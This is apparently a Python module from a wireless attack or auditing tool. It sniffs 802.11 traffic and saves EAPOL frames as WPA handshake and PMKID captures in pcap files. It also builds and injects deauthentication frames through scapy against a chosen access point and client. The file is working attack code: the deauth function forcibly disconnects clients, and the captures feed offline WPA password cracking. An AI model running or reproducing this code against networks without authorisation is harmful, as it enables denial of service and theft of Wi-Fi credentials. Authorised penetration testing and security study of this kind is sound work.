from __future__ import annotations

import struct
import time
from pathlib import Path

from .models import InjectionResult
from .paths import resolve_outdir
from .radio import Capability
from .scan import _sniff_frames, _strip_radiotap

PCAP_MAGIC = 0xA1B2C3D4
LINKTYPE_IEEE802_11 = 105
EAPOL_ETHERTYPE = b"\x88\x8e"


class InjectionUnsupportedError(RuntimeError):
    """The selected adapter cannot inject frames."""


def _pcap_write(path: Path, frames: list[bytes]) -> None:
    with path.open("wb") as handle:
        handle.write(
            struct.pack("<IHHIIII", PCAP_MAGIC, 2, 4, 0, 0, 65535, LINKTYPE_IEEE802_11)
        )
        for raw in frames:
            now = time.time()
            seconds = int(now)
            microseconds = int((now - seconds) * 1_000_000)
            handle.write(struct.pack("<IIII", seconds, microseconds, len(raw), len(raw)))
            handle.write(raw)


def verify_capture(path: Path | str) -> bool:
    data = Path(path).read_bytes()
    if len(data) < 24 or struct.unpack_from("<I", data, 0)[0] != PCAP_MAGIC:
        return False
    offset = 24
    found = False
    while offset + 16 <= len(data):
        _, _, included, _ = struct.unpack_from("<IIII", data, offset)
        offset += 16
        if included <= 0 or offset + included > len(data):
            return False
        if EAPOL_ETHERTYPE in data[offset : offset + included]:
            found = True
        offset += included
    return found


def _capture_eapol(cap: Capability, duration: float, prefix: str) -> Path:
    frames: list[bytes] = []

    def on_frame(raw: bytes) -> None:
        if EAPOL_ETHERTYPE in _strip_radiotap(raw):
            frames.append(raw)

    _sniff_frames(cap.iface, on_frame, duration)
    path = resolve_outdir() / f"{prefix}-{cap.iface}-{int(time.time())}.pcap"
    _pcap_write(path, frames)
    return path


def capture_handshake(cap: Capability, duration: float) -> Path:
    return _capture_eapol(cap, duration, "handshake")


def capture_pmkid(cap: Capability, duration: float) -> Path:
    return _capture_eapol(cap, duration, "pmkid")


def build_deauth(bssid: str, client: str) -> bytes:
    bssid_bytes = bytes.fromhex(bssid.replace(":", ""))
    client_bytes = bytes.fromhex(client.replace(":", ""))
    reason_disassoc_inactivity = b"\x03\x00"
    return (
        b"\xc0\x00\x00\x00"
        + client_bytes
        + bssid_bytes
        + bssid_bytes
        + b"\x00\x00"
        + reason_disassoc_inactivity
    )


def _send_frame(iface: str, frame: bytes) -> None:
    from scapy.packet import Raw
    from scapy.sendrecv import sendp

    sendp(Raw(frame), iface=iface, verbose=False)


def deauth(cap: Capability, bssid: str, client: str, count: int = 1) -> InjectionResult:
    if not cap.can_inject:
        raise InjectionUnsupportedError(f"{cap.iface} cannot inject frames")
    frame = build_deauth(bssid, client)
    for _ in range(count):
        _send_frame(cap.iface, frame)
    return InjectionResult(sent=count)
